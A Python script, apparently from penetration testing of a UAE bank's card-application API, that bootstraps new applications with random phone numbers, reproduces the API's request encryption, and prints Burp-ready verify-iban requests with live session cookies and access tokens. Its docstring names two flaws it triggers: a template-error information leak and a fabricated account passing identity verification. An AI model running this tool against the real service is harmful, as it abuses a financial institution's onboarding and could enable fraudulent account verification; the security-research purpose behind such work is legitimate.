#!/usr/bin/env python3
"""Generate a ready-to-replay verify-iban request for Burp + decrypted response.

Usage:
  .venv/bin/python scripts/burp_verify_iban.py [IBAN ...] [--emit FILE]

Default IBANs:
  AE070331234567890123456  -> unmapped bank code 033 (FreeMarker template error leak)
  AE780031234567890123456  -> ADCB bank 003, fabricated account (eidaMatchFlag=Y false positive)
"""
import sys, json, random, time
from pathlib import Path
sys.path.insert(0, "scripts")
from api_probe1 import bootstrap_new_app
from uoj_client import BASE, SITE, UOJClient, jse_encrypt, sha512_hex

def main():
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    emit = None
    if "--emit" in sys.argv:
        emit = sys.argv[sys.argv.index("--emit") + 1]
        if emit in args: args.remove(emit)
    ibans = args or ["AE070331234567890123456", "AE780031234567890123456"]

    c, app, j3 = bootstrap_new_app(f"97150{random.randint(1000000,9999999)}")
    tok = c.s.headers.get("Authorization", "")
    print("appRefNo:", app)
    print("session cookies:", ", ".join(c.s.cookies.get_dict().keys()))
    print("Authorization (accessToken):", tok[:60] + "...")
    print("=" * 100)

    out = []
    for iban in ibans:
        payload = {"iban": iban, "appRefNo": app}
        path = "verify-iban"
        salt = sha512_hex(c.enc_key + path)
        iv = sha512_hex("F27D5C9927726BCEFE7510B1BDD3D126" + path + c.enc_key)
        body = {"data": jse_encrypt(c.enc_key, salt, iv, json.dumps(payload, separators=(",", ":")))}
        r, resp = c._post(BASE + "/cc/api/v1/" + path, payload, "post", "cc", path)

        print(f"\n### IBAN: {iban}")
        print("POST " + BASE + "/cc/api/v1/" + path)
        print("Headers:")
        print("  Content-Type: application/json")
        print("  Accept: application/json")
        print("  Authorization: " + tok)
        print("  Cookie: " + "; ".join(f"{k}={v}" for k, v in c.s.cookies.get_dict().items()))
        print("Body (send as-is, encrypted):")
        print(json.dumps(body))
        print(f"HTTP {r.status_code}")
        print("Decrypted response:")
        print(json.dumps(resp, indent=1, ensure_ascii=False))
        out.append({"iban": iban, "request_body": body, "status": r.status_code, "response": resp})

    if emit:
        Path(emit).write_text(json.dumps({"appRefNo": app, "authorization": tok,
                                          "cookies": c.s.cookies.get_dict(), "calls": out}, indent=1, ensure_ascii=False))
        print("\nSaved replay bundle:", emit)

if __name__ == "__main__":
    main()
